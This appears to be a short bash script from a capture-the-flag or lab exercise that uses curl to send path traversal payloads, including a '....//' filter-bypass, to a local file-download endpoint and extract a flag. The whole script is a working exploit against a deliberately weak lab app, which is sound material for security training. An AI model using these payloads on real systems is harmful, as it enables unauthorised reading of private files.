#!/usr/bin/env bash
# 18 Path traversal from a Kali terminal: plain ../ is stripped once, so ....// collapses into ../ (curl --path-as-is not needed: it's a parameter).
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5000/files/download
for n in ../../secret/traversal_flag.txt ..././downloads/report.txt ....//....//secret/traversal_flag.txt; do
  printf '%-42s -> %s\n' "$n" "$(curl -s -o /tmp/wk/w18 -w '%{http_code}' -G $U --data-urlencode "name=$n")"
done
cat /tmp/wk/w18; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w18 | head -1)"
